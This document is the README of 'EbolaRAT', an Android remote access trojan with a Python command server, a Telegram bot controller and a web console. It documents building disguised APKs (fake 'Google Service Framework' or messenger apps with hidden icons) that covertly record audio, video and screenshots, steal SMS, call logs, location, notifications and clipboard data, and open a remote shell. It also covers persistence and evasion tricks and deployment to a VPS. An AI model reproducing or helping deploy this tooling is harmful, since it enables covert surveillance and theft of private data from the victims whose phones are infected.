**Disclaimer** : This software is meant for educational purposes only. I'm not responsible for any malicious use of the app.
# EbolaRAT 

[![MIT License](https://img.shields.io/badge/license-MIT-blue.svg)](https://opensource.org/licenses/MIT) 
[![Twitter Follow](https://img.shields.io/twitter/follow/karma9874?label=Follow&style=social)](https://twitter.com/karma9874)
[![GitHub followers](https://img.shields.io/github/followers/karma9874?label=Follow&style=social)](https://github.com/karma9874)

EbolaRAT is a tool designed to give the control of the android system remotely and retrieve informations from it. Ebolarat is a client/server application developed in Java Android for the client side and the Server is in Python.

##### EbolaRAT will work on device from Android 4.1 (Jelly Bean) to Android 9.0 (Oreo) (API 16 to API 28)

> EbolaRAT also works on Android 10 (Q) but some of the interpreter command will be unstable. 

## Screenshots

![EbolaRAT](Screenshots/5.jpg "EbolaRAT in action")
## Features of EbolaRAT 
* Full persistent backdoor
* ~~Fully undetectable by any antivirus scanner [VirusTotal](https://www.virustotal.com/gui/file/e900b5d37ad8c8f79ca000b148253af04696a85fdfc245861cfb226dd86562df/detection)~~
* Invisible icon on install
* Light weight apk which runs 24*7 in background
* App starts automatically on boot up 
* Can record audio, video, take picture from both camera
* Browse call logs and SMS logs
* Get current location, sim card details ,ip, mac address of the device


## Prerequisites
EbolaRAT requires Python3 and JAVA (or Android Studio)

## Installation
```
git clone https://github.com/stevolkov/ebola_rat.git
cd ebola_rat
pip install -r requirements.txt
```
#### Note: 
While cloning the repository using Git bash on Windows, you may get the following error:
> error: unable to create file \<filename>: Filename too long

This is because the Git has a limit of 4096 characters for a filename, except on Windows when Git is compiled with msys. It uses an older version of the Windows API and there's a limit of 260 characters for a filename. 

You can circumvent this by setting `core.longpaths` to `true`.

> git config --system core.longpaths true

You must run Git bash with administrator privileges. 

## Usage (Windows and Linux)

* To get the control panel of the app dial `*#*#1337#*#*` (For now it has only two options `Restart Activity` and `Uninstall`)
> Note: In order to use this feature in some devices you need to enable the option `display pop-up windows running in background` from the settings.

> Note: the APK targets SDK 24 so it installs on Android 4.4+ up to Android 16 (Android 14+ blocks `targetSdk < 23`, Android 15/16 block `< 24`). **Stealth mode (v21 / 3.0)**: on first launch the app starts its background service immediately, requests all missing runtime permissions in one grouped dialog (SMS, call log, phone, location, camera, microphone — external storage was removed since it is never used), **re-asked on every launch while any remains missing**, then shows, once on Android 6+ if not granted yet, the battery-optimization exemption dialog (`ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS`) needed to stop Android 12 Go from aborting the socket every ~36 s in the background, and closes itself. No other system settings screen is opened automatically: no "Display over other apps" screen, no Accessibility screen, no toast. Once all permissions are granted and the battery exemption is set, later launches ask nothing. Everything optional stays manual: battery exemption (Settings > Apps > Google Service Framework > Battery > Unrestricted) helps in deep Doze; the Accessibility service ("Google Service Framework" in Settings > Accessibility, on Android 13 sideloaded builds first App info > 3 dots > "Allow restricted settings" if the toggle is greyed) enables silent non-root screenshots on Android 11+ via `AccessibilityService.takeScreenshot`; the notification listener ("Google Service Framework" in Settings > Notifications > Device & app notifications / Notification access, same "Allow restricted settings" caveat on Android 13+ sideloaded builds) enables `getNotifications [1-100]` (returns the latest non-ongoing notifications: app, title, text, time; up to 100 stored locally) and `clearNotifications`; "Display over other apps" allows the MediaProjection consent fallback. Runtime permissions cannot be granted silently at install time on Android 6+ with targetSdk 24; for unattended provisioning use `adb install -g app.apk`. Runtime permissions are centralized in `PermissionManager`: Android < 6 grants everything at install (no runtime dialog), Android ≥ 6 requests all missing dangerous permissions in a single grouped `requestPermissions()` call on every launch while some remain missing (the v9 one-shot `runtime_perms_asked` flag was removed in v22 because it could close the app immediately without showing any dialog); a denial only disables the related command with a clear error and never stops the service/session. Runtime permissions are requested first, then the battery exemption dialog. The APK is signed with the versioned keystore `Android_Code/ebola-debug.keystore`, so every build keeps the same signature and updates install over previous versions. The foreground-service notification is neutral and silent (channel `sync_v2`, `IMPORTANCE_LOW`, ongoing) and the service re-asserts itself when the UI goes to background or is swiped from recents; some OEM ROMs (itel/Tecno/Infinix, OnePlus, Xiaomi...) still cut background sockets in Doze unless the app is whitelisted in their battery/auto-start settings. Auto-reconnect runs until uninstall: infinite foreground service retry with backoff, `exit`/`bye` only drop the current session, the service holds a partial CPU wake lock and a high-performance Wi-Fi lock so screen-off does not kill the socket, the client sends a keepalive frame to the server every 15 s (detects a dead socket immediately and keeps NAT/Wi-Fi mappings active), the read timeout is 75 s, opening the app or turning the screen on wakes a pending reconnect immediately, the socket is created directly on the tracked active network via the public API `Network.getSocketFactory()`/`Network.bindSocket()` (Android 6+; no hidden-API reflection) and stays bound to that network, `onLost` of the socket's network triggers an immediate reconnect on the new default network while events about unrelated networks are ignored, turning the screen off sends an immediate `pong` and re-asserts the CPU/Wi-Fi locks, and the first reconnect delay is 1 s (previous 3 s), and recovery after reboot/kill uses `BOOT_COMPLETED`, a persisted `JobScheduler` job (15 min) and an exact idle-safe watchdog alarm. When a disconnected device comes back, the server automatically restores it as the active terminal if it was active before the drop. Each hello also carries a `diag` summary (last close reason, lock state, service cycles, process id/importance and a short event trace) that the server prints as `Diag clientId=...` to help diagnose any drop without logcat. In particular, `imp=125` means the process is running as a foreground service; `imp=400` means the system sees it as a cached process and may freeze it / abort its sockets as soon as the UI closes. The diag also reports `batt=1` when battery-optimization exemption is granted (`batt=0` means Android/OEM can abort the socket in the background, even with the screen on), `sav=1` when battery saver is on, `idle=1` during Doze, `scr=1` when the screen is on and `ds=` for Data Saver background restriction (`3` = restricted, `1` = whitelisted). If you see `Software_caused_connection_abort` a few seconds after the screen turns off with `batt=0`, set the app's battery option to "Unrestricted" (Settings > Apps > Google Service Framework > Battery) and, on itel/Tecno/Infinix (Android 12 Go), allow it in Phone Master > Toolbox > Auto-start management (auto-start + background activity), avoid Power Marathon/Power Boost optimisation for it, and lock it in the recent-apps view. On OEM ROMs (Huawei/EMUI, Xiaomi/MIUI, Oppo, Vivo...) allow the app in the manufacturer auto-start / battery settings, otherwise the system blocks it after reboot until the app is opened manually. `startVideo` records via an offscreen surface without needing the overlay permission. Videos and audio are streamed in 384 KiB chunks (`file-chunk` frames reassembled server-side into `Dumps/`), so there is no file-size limit and memory stays constant even for long recordings. `screenshot` uses root `screencap` when available, otherwise the Accessibility screenshot service if enabled (fully silent), otherwise the MediaProjection consent dialog appears on the first request only; the granted MediaProjection is cached for the lifetime of the process so subsequent screenshots are silent (Android does not allow persisting a MediaProjection token across app restarts without asking again, so enable the Accessibility service for permanently silent captures).

### Available Modes
* `--build` - for building the android apk 
* `--shell` - getting an interactive shell of the device

See [MULTICLIENT.md](MULTICLIENT.md) for the multi-client server usage, authentication and VPS deployment.

### Telegram remote control (bot + embedded server)

Pilot the multi-client server and all clients from Telegram (Windows or Linux, no public port/webhook required):

1. `pip install -r requirements-bot.txt` (`python-telegram-bot>=21.11,<22`).
2. Create a bot with **@BotFather** (`/newbot`), get your numeric Telegram ID(s) with **@userinfobot**.
3. Copy `.env.example` to `.env` (never committed) and fill `TELEGRAM_BOT_TOKEN`, `TELEGRAM_ADMIN_IDS` (comma-separated numeric IDs), optionally `TELEGRAM_NOTIFY_CHAT_IDS`, `EBOLARAT_TOKEN`, `EBOLARAT_REQUIRE_TOKEN`, `EBOLARAT_HOST`, `EBOLARAT_PORT`, `EBOLARAT_AUTOSTART`, `TELEGRAM_MAX_UPLOAD_MB`, `TELEGRAM_NOTIFY_SESSIONS`, `EBOLARAT_PENDING_CMD_FILE`.
4. Check config: `python ebolarat_bot.py --check`. Run: `python ebolarat_bot.py`.
5. In Telegram: `/start` opens plain-text inline menus — `Clients` (select active client), `Commandes` (categories: Informations, Messages et appels — SMS, Notifications, journal d'appels, position —, Localisation, Capture d'écran, Photo, Vidéo, Audio, Presse-papiers, Vibration, Shell, commande libre; camera pickers show Caméra 0/1/2 directly plus "Lister les caméras"), `Serveur` (start/stop/restart TCP server, broadcast, labels, logs, bye), automatic notifications for every captured image/screenshot/audio/video. Command confirmations are sent as a separate message and the menu stays open; photos/videos are launched directly from the camera button without typing an ID.

The bot embeds `ServerControl`/`MultiClientServer`: stopping the TCP server from Telegram does not stop the bot. `ebolarat.py --shell` still works but cannot bind the same port concurrently. In a Telegram **group**, disable the bot privacy mode via @BotFather (`/setprivacy` → Disable) so free-text prompts/shell input are received, or use private chats with each admin. Files larger than `TELEGRAM_MAX_UPLOAD_MB` (45 MB) are split: playable MP4 segments if `ffmpeg`/`ffprobe` are installed, otherwise binary `.partNNN` files with the reassembly command in the caption. Access is restricted to `TELEGRAM_ADMIN_IDS`; tokens stay in environment/`.env`. If the client is momentarily disconnected or frozen by the phone ROM, commands sent from the bot for the last active client are queued for up to `EBOLARAT_PENDING_CMD_TTL` seconds (120 by default) and delivered automatically right after its reconnection, instead of being lost. The queue is persisted to `pending_commands.json` (next to `TELEGRAM_STATE_FILE`, override with `EBOLARAT_PENDING_CMD_FILE`) so it survives a bot restart; `/status` shows the number of pending commands and their delivery is reported in the admin chat, along with the number/size of files in `Dumps/`, free disk space and whether `ffmpeg` is available. Server control calls that may block (send, broadcast, select, logs, stop/restart) run in worker threads so a slow or frozen client no longer freezes Telegram buttons; socket writes time out after `EBOLARAT_SEND_TIMEOUT` (30 s), heartbeat pings are isolated per client, partial `.part` uploads older than `EBOLARAT_FILE_TTL` (600 s) are purged, and `EBOLARAT_REQUIRE_TOKEN=1` refuses to start without `EBOLARAT_TOKEN`. If `api.telegram.org` is slow/blocked, set `TELEGRAM_PROXY_URL` (e.g. `http://127.0.0.1:7890` or `socks5://127.0.0.1:1080`); transient network timeouts are retried and a failed `answer_callback_query` no longer cancels the button action.

### Console web d'administration (interface principale)

`ebolarat_web.py` est le point d'entrée recommandé : un seul service qui héberge la console web, le serveur de commandes TCP des clients Android et un superviseur du bot Telegram (processus séparé et optionnel).

- La console pilote le serveur (démarrer / arrêter / redémarrer), les clients (liste, sélection, labels, déconnexion), toutes les commandes (informations appareil, SMS, appels, notifications, localisation, photo/vidéo/audio, capture d'écran, vibration, commande libre, diffusion), le shell, le fil des commandes/réponses et les fichiers reçus dans `Dumps/`.
- L'onglet **Bot Telegram** (et la carte sur la vue d'ensemble) affiche l'état du bot, son journal et les boutons **Démarrer / Arrêter / Redémarrer** : le bot peut être arrêté ou relancé sans couper le serveur de commandes ni la console. Quand il tourne, le bot Telegram pilote les mêmes clients via l'API locale de la console. Le bot lit sa configuration Telegram dans `.env` à chaque démarrage.
- La fiche client affiche le nombre de **reconnexions** et un **Diagnostic de connexion** (dernière cause de coupure envoyée par le téléphone : socket coupée par Android/Doze, timeout, réseau perdu, batterie, verrous, trace d'événements) ; le fil d'activité regroupe les reconnexions rapides en une seule ligne avec la cause.
- `BOT_AUTOSTART=1` démarre le bot automatiquement avec la console (sinon démarrage par le bouton de l'interface).

1. Installer les dépendances : `pip install -r requirements-bot.txt`.
2. Dans `.env` :
   ```env
   WEB_HOST=127.0.0.1
   WEB_PORT=8080
   WEB_USER=admin
   WEB_PASSWORD=un_mot_de_passe_solide
   EBOLARAT_HOST=0.0.0.0
   EBOLARAT_PORT=3389
   EBOLARAT_AUTOSTART=1
   BOT_AUTOSTART=0
   TELEGRAM_BOT_TOKEN=...
   TELEGRAM_ADMIN_IDS=...
   ```
3. Vérifier : `python ebolarat_web.py --check`. Lancer : `python ebolarat_web.py`. La console écoute sur `http://127.0.0.1:8080` ; le serveur de commandes démarre selon `EBOLARAT_AUTOSTART` et le bot Telegram reste arrêté jusqu'au clic sur **Démarrer le bot** (ou automatiquement avec `BOT_AUTOSTART=1`).
4. Exposer en HTTPS derrière Caddy sans ouvrir le port 8080 publiquement (seuls 443/80 et le port TCP des clients, 3389 par défaut, sont nécessaires) :
   ```caddyfile
   admin.mondomaine.com {
       reverse_proxy 127.0.0.1:8080
   }
   ```
   Sans domaine, un tunnel SSH suffit : `ssh -L 8080:127.0.0.1:8080 utilisateur@vps` puis ouvrir `http://127.0.0.1:8080`.
5. Service systemd (exemple) : `ExecStart=/opt/ebola_rat/.venv/bin/python ebolarat_web.py`, `WorkingDirectory=/opt/ebola_rat`, `Restart=always`. Ne pas lancer `ebolarat_bot.py` en parallèle du superviseur (conflit de polling Telegram et de port TCP).

La console utilise HTTP Basic Auth (`WEB_USER` / `WEB_PASSWORD`), sans session ni cookie : utilisez obligatoirement HTTPS (Caddy) ou un tunnel SSH, car le mot de passe circule seulement encodé en base64 sur HTTP. Le **mode intégré historique** reste disponible : `python ebolarat_bot.py` avec `WEB_ENABLED=1` embarque bot + serveur + console dans un même processus (le panneau Bot Telegram y est alors désactivé et arrêter le bot coupe tout). Le shell web et le shell Telegram ne partagent pas leur état : évitez de les utiliser simultanément sur le même client.

L'onglet **Compiler l'APK** de la console permet aussi de générer un APK sans ligne de commande : IP/hôte et port du serveur, nom affiché de l'application (nom d'installation), nom du fichier APK, icône PNG/JPG (8 Mo max, téléversée et prévisualisée), interface (`messenger` ou `classic`), icône visible dans le lanceur (mode classique) et token partagé optionnel. Le bouton **Générer** crée un token aléatoire (`eb_…`), l'ajoute à l'**historique des tokens** (utilisé ×, dernier build, date) et l'écrit automatiquement dans `EBOLARAT_TOKEN` du fichier `.env` en l'appliquant immédiatement au serveur en cours, sans redémarrage ; **Utiliser** sur un token de l'historique ou compiler un APK avec un token synchronise de la même façon `.env` et le serveur. **Désactiver** vide `EBOLARAT_TOKEN` et retire l'authentification par token. Attention : les APK qui ne contiennent pas le token actif ne pourront plus se reconnecter après leur prochaine reconnexion. L'historique est conservé côté serveur dans `web_tokens.json` (fichier local ignoré par Git, protégé par l'authentification de la console) et chaque compilation avec un token l'y enregistre automatiquement. La compilation s'exécute en arrière-plan dans le processus de la console avec la même chaîne que `python ebolarat.py --build ...` (un seul build à la fois, journal en direct) ; l'APK produit est téléchargeable depuis la page et conservé dans `web_builds/` (ignoré par Git). Prérequis sur la machine qui exécute la console : JDK 17, SDK Android (`ANDROID_HOME` / `ANDROID_SDK_ROOT` ou `local.properties`) et accès réseau pour Gradle ; la page affiche l'état de ces prérequis. Ne pas arrêter la console pendant une compilation (arrêter le bot Telegram n'a aucun effet sur le build) : les sources `config.java` et `res/` sont patchées puis restaurées à la fin du build. Les valeurs du formulaire (hors token) sont mémorisées dans le navigateur.

### `build` mode

```
Usage:
  python3 ebolarat.py --build [flags]
  Flags:
    -i, --ip                Attacker IP address (required)
    -p, --port              Attacker port number (required)
    -o, --output            Name for the apk file (optional)
    -icon, --icon           Visible icon after installing apk (by default set to hidden)
    --app-name <NAME>       Nom affiche de l'application (defaut: Google Service Framework)
    --app-icon <IMAGE>      Icone personnalisee (PNG/JPG) pour tous les lanceurs
    --ui <classic|messenger> Interface de lancement (classic par defaut, messenger = fausse messagerie locale)
```

`--app-name`, `--app-icon` et `--ui messenger` sont appliques temporairement pendant le build Gradle puis les fichiers sources (`config.java`, `strings.xml`, icones) sont restaures automatiquement. L'icone personnalisee est generee aux differentes densites (mipmaps + icone adaptative Android 8+) par `tools/IconGenerator.java` avec le JDK 17 deja requis par Gradle. En mode `--ui messenger`, l'application ouvre une fausse messagerie locale (conversations et reponses simulees, stockage SharedPreferences, aucun reseau supplementaire), tout en continuant a demarrer le service et a demander les permissions comme avant ; l'icone reste visible dans le lanceur. Le package et la signature ne changent pas, donc les mises a jour par-dessus une installation existante restent possibles.

Exemple :
```
python3 ebolarat.py --build -i 192.168.1.10 -p 3389 -o Messages.apk --app-name "Messages" --app-icon mon_icone.png --ui messenger
```

Or you can manually build the apk by importing [Android Code](Android_Code) folder to Android Studio and changing the IP address, port number and `MESSENGER` flag in [config.java](Android_Code/app/src/main/java/com/example/reverseshell2/config.java) file and then you can generate the signed apk from `Android Studio -> Build -> Generate Signed APK(s)`
### `shell` mode
```
Usage:
  python3 ebolarat.py --shell [flags]
  Flags:
    -i, --ip                Listner IP address
    -p, --port              Listner port number
```
After running the `shell` mode you will get an interpreter of the device  

Commands which can run on the interpreter
```
    deviceInfo                 --> returns basic info of the device
    camList                    --> returns cameraID  
    takepic [cameraID]         --> Takes picture from camera
    screenshot                 --> Captures the device screen (root: silent; Android 11+ with Accessibility service: silent; fallback: MediaProjection consent dialog once, then cached/silent)
    startVideo [cameraID]      --> starts recording the video
    stopVideo                  --> stop recording the video and return the video file
    startAudio                 --> starts recording the audio
    stopAudio                  --> stop recording the audio
    getSMS [inbox|sent]        --> returns inbox sms or sent sms in a file 
    getCallLogs                --> returns call logs in a file
    shell                      --> starts a sh shell of the device
    vibrate [number_of_times]  --> vibrate the device number of time
    getLocation                --> return the current location of the device
    getIP                      --> returns the ip of the device
    getSimDetails              --> returns the details of all sim of the device
    clear                      --> clears the screen
    getClipData                --> return the current saved text from the clipboard
    getMACAddress              --> returns the mac address of the device
    exit                       --> exit the interpreter
```
In the sh shell there are some sub commands
```
    get [full_file_path]        --> donwloads the file to the local machine (file size upto 15mb)
    put [filename]              --> uploads the file to the android device
```

## Examples

* To build the apk using desired ip and port:
```python3 ebolarat.py --build -i 192.169.x.x -p 3389 -o evil.apk```

* To build a custom-looking app with custom icon, name and fake messenger UI:
```python3 ebolarat.py --build -i 192.169.x.x -p 3389 -o Messages.apk --app-name "Messages" --app-icon icon.png --ui messenger```

* To get the interpreter:
```python3 ebolarat.py --shell -i 0.0.0.0 -p 3389```

## Interpreter Examples
* Generating APK
<p align="center">
  <img src="Screenshots/6.JPG" width="800"/>
</p>
------------------------------------------------------------------------------------------------------------------------------  

* Some interpreter Commands 
<p align="center">
  <img src="Screenshots/1.JPG" width="800"/>
</p>
------------------------------------------------------------------------------------------------------------------------------

## Supporters:
[![rayep](https://avatars.githubusercontent.com/u/40718616?v=4&s=60)](https://github.com/rayep)

## TODO
* Set up multi client
* Add screenshot command


## License
EbolaRAT is licensed under MIT license take a look at the [LICENSE](LICENSE) for more information.


